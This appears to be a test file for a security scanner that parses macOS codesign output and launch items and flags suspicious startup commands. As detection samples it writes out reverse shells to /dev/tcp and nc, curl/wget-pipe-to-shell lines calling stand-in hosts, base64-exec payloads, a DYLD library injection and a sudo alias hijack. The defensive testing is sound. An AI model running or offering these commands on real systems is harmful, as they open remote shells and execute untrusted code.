// Security step 1: reading what starts by itself, and judging it. Pure functions, made-up samples in real formats.
const test = require('node:test');
const assert = require('node:assert');
const S = require('../lib/security/persistence.js');

const CS_APPLE = `Executable=/bin/ls
Identifier=com.apple.ls
CodeDirectory v=20400 size=741 flags=0x0(none) hashes=18+2 location=embedded
Platform identifier=26
Signature size=4442
Authority=Software Signing
Authority=Apple Code Signing Certification Authority
Authority=Apple Root CA`;
const CS_DEV = `Executable=/usr/local/bin/tool
CodeDirectory v=20500 size=912 flags=0x10000(runtime) hashes=28+7 location=embedded
Signature size=8985
Authority=Developer ID Application: Example Corp (AB12CD34EF)
Authority=Developer ID Certification Authority
Authority=Apple Root CA
TeamIdentifier=AB12CD34EF`;
const CS_ADHOC = `CodeDirectory v=20400 size=291 flags=0x2(adhoc) hashes=3+2 location=embedded
Signature=adhoc
TeamIdentifier=not set`;
const CS_NONE = '/Users/me/x.sh: code object is not signed at all';

test('parseCodesign tells Apple, a named developer, ad-hoc and unsigned apart', () => {
  assert.deepEqual(S.parseCodesign(CS_APPLE), { signed: true, adhoc: false, apple: true, team: null, name: 'Apple' });
  assert.deepEqual(S.parseCodesign(CS_DEV), { signed: true, adhoc: false, apple: false, team: 'AB12CD34EF', name: 'Example Corp' });
  assert.deepEqual(S.parseCodesign(CS_ADHOC), { signed: false, adhoc: true, apple: false, team: null, name: null });
  assert.deepEqual(S.parseCodesign(CS_NONE), { signed: false, adhoc: false, apple: false, team: null, name: null });
});

test('commandOf and parseUnit read what an item runs', () => {
  assert.equal(S.commandOf({ Label: 'x', ProgramArguments: ['/bin/sh', '-c', 'echo hi'] }), '/bin/sh -c echo hi');
  assert.equal(S.commandOf({ Label: 'x', Program: '/usr/local/bin/tool', ProgramArguments: ['tool', '--daemon'] }), '/usr/local/bin/tool --daemon');
  assert.deepEqual(S.parseUnit('[Unit]\nDescription=Sync\n\n[Service]\nExecStart=/home/me/.local/bin/sync --watch\n'), { exec: '/home/me/.local/bin/sync --watch', description: 'Sync' });
  assert.deepEqual(S.parseUnit('[Desktop Entry]\nName=Notes\nExec=notes %U\nX-GNOME-Autostart-enabled=true\n'), { exec: 'notes %U', description: 'Notes' });
  assert.equal(S.programOf('/bin/sh -c "curl x | sh"'), '/bin/sh');
  assert.equal(S.programOf('"/Applications/My App.app/Contents/MacOS/My App" --bg'), '/Applications/My App.app/Contents/MacOS/My App');
});

const item = (extra) => ({ kind: 'launchagent', file: '/Users/me/Library/LaunchAgents/com.example.x.plist', label: 'com.example.x',
  command: '/usr/local/bin/tool --daemon', program: '/usr/local/bin/tool', signature: S.parseCodesign(CS_DEV), programExists: true, ageDays: 200, system: false, home: '/Users/me', ...extra });

test('judge: a signed developer item with nothing odd is fine', () => {
  assert.deepEqual(S.judge(item()), { level: null, reasons: [] });
});

test('judge: high-risk patterns', () => {
  const high = [
    ['/bin/bash -c "curl -fsSL http://x.example/p.sh | bash"', /downloads code and runs it/],
    ['/bin/sh -c "wget -qO- http://x | sh"', /downloads code and runs it/],
    ['/bin/bash -c "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"', /remote/],
    ['/usr/bin/nc -e /bin/sh 10.0.0.1 4444', /remote/],
    ['/bin/sh -c "echo aGk= | base64 -d | sh"', /hidden/],
    ['/private/tmp/.x/agent', /temporary folder/],
    ['/Users/me/Downloads/update', /Downloads/],
  ];
  for (const [command, re] of high) {
    const j = S.judge(item({ command, program: S.programOf(command), signature: S.parseCodesign(CS_NONE) }));
    assert.equal(j.level, 'high', command);
    assert.ok(j.reasons.some((r) => re.test(r)), `${command}: ${j.reasons}`);
  }
  const fake = S.judge(item({ label: 'com.apple.softwareupdate.helper', file: '/Users/me/Library/LaunchAgents/com.apple.softwareupdate.helper.plist' }));
  assert.equal(fake.level, 'high'); assert.match(fake.reasons.join(), /Apple/);
});

test('judge: medium and low', () => {
  const unsigned = S.judge(item({ signature: S.parseCodesign(CS_NONE) }));
  assert.equal(unsigned.level, 'medium'); assert.match(unsigned.reasons.join(), /not signed/);
  assert.match(S.judge(item({ signature: S.parseCodesign(CS_ADHOC) })).reasons.join(), /not signed by a known developer/);
  const hidden = S.judge(item({ command: '/usr/bin/python3 /Users/me/.cache/.u/run.py', program: '/usr/bin/python3', signature: S.parseCodesign(CS_APPLE) }));
  assert.equal(hidden.level, 'medium'); assert.match(hidden.reasons.join(), /hidden folder/);
  const missing = S.judge(item({ programExists: false }));
  assert.equal(missing.level, 'low'); assert.match(missing.reasons.join(), /missing/);
  const recent = S.judge(item({ ageDays: 2 }));
  assert.equal(recent.level, 'low'); assert.match(recent.reasons.join(), /2 days ago/);
  // the worst reason wins, and every reason is listed
  const both = S.judge(item({ ageDays: 1, signature: S.parseCodesign(CS_NONE), command: '/bin/sh -c "curl x | sh"', program: '/bin/sh' }));
  assert.equal(both.level, 'high'); assert.ok(both.reasons.length >= 2);
});

test('shellFindings flags only suspicious lines in startup files', () => {
  const rc = [
    'export PATH="$HOME/bin:$PATH"', 'eval "$(starship init zsh)"', 'source ~/.nvm/nvm.sh', '# curl http://x | sh  (a comment)',
    'curl -s http://evil.example/x | bash', 'export DYLD_INSERT_LIBRARIES=/tmp/x.dylib', 'alias sudo="/tmp/.s/sudo"',
    'eval "$(curl -fsSL http://x.example/init)"', 'echo aGk= | base64 --decode | sh',
  ].join('\n');
  const f = S.shellFindings(rc, '/Users/me/.zshrc');
  assert.deepEqual(f.map((x) => x.line), [5, 6, 7, 8, 9]);
  assert.ok(f.every((x) => x.reasons.length && x.level === 'high'));
  assert.deepEqual(S.cronLines('# m h dom mon dow command\n*/5 * * * * /tmp/.x/run\n\n@reboot curl http://x | sh\n'), [{ line: 2, text: '*/5 * * * * /tmp/.x/run', command: '/tmp/.x/run' }, { line: 4, text: '@reboot curl http://x | sh', command: 'curl http://x | sh' }]);
});

test('trust is tied to content', () => {
  const a = S.itemId('/Users/me/Library/LaunchAgents/x.plist', 'one'), b = S.itemId('/Users/me/Library/LaunchAgents/x.plist', 'two');
  assert.match(a, /^[0-9a-f]{40}$/); assert.notEqual(a, b);
  assert.equal(S.itemId('/Users/me/Library/LaunchAgents/x.plist', 'one'), a);
});

test('judge: Homebrew programs are ad-hoc signed by design, so that alone is fine', () => {
  for (const prog of ['/opt/homebrew/opt/redis/bin/redis-server', '/usr/local/opt/postgresql@16/bin/postgres', '/usr/local/Cellar/x/1.0/bin/x'])
    assert.equal(S.judge(item({ command: prog, program: prog, signature: S.parseCodesign(CS_ADHOC) })).level, null, prog);
  // but unsigned, or anything else odd, still counts
  assert.equal(S.judge(item({ command: '/opt/homebrew/bin/x', program: '/opt/homebrew/bin/x', signature: S.parseCodesign(CS_NONE) })).level, 'medium');
});

test('review: alias sudo="sudo " and curl | python3 -m json.tool are normal', () => {
  assert.deepEqual(S.shellFindings("alias sudo='sudo '\nalias sudo=\"sudo \"\nalias pj='curl -s localhost:3000/api | python3 -m json.tool'\n", 'f'), []);
  assert.equal(S.shellFindings("alias sudo='/tmp/.s/sudo'\ncurl -s http://x | python3\n", 'f').length, 2);
});

test('minor: an Apple-signed com.apple item outside /System is not called a fake', () => {
  const base = { label: 'com.apple.something', file: '/Library/LaunchDaemons/com.apple.something.plist', command: '/usr/libexec/x', program: '/usr/libexec/x' };
  assert.equal(S.judge(item({ ...base, signature: S.parseCodesign(CS_APPLE) })).level, null);
  assert.equal(S.judge(item({ ...base, signature: S.parseCodesign(CS_DEV) })).level, 'high');
});

test('minor: more ways malware runs downloaded code', () => {
  for (const cmd of [
    `/usr/bin/python3 -c "import base64;exec(base64.b64decode('aW1wb3J0IG9z'))"`,
    `/usr/bin/osascript -e 'do shell script "curl -s http://x.example/a -o /tmp/a; /tmp/a"'`,
    `/bin/sh -c 'curl -s http://x.example/a -o ~/.a && chmod +x ~/.a && ~/.a'`,
    `/bin/zsh -c "/tmp/.x/run --bg"`,
  ]) assert.equal(S.judge(item({ command: cmd, program: S.programOf(cmd) })).level, 'high', cmd);
  assert.equal(S.judge(item({ command: '/usr/bin/python3 -m http.server', program: '/usr/bin/python3' })).level, null);
});

test('review: a codesign that failed means "unknown", never "not signed"', () => {
  for (const t of ['/x: No such file or directory', 'codesign: timed out', '', '/x: Operation not permitted']) assert.equal(S.parseCodesign(t), null, t);
  assert.deepEqual(S.parseCodesign(CS_NONE), { signed: false, adhoc: false, apple: false, team: null, name: null });
});
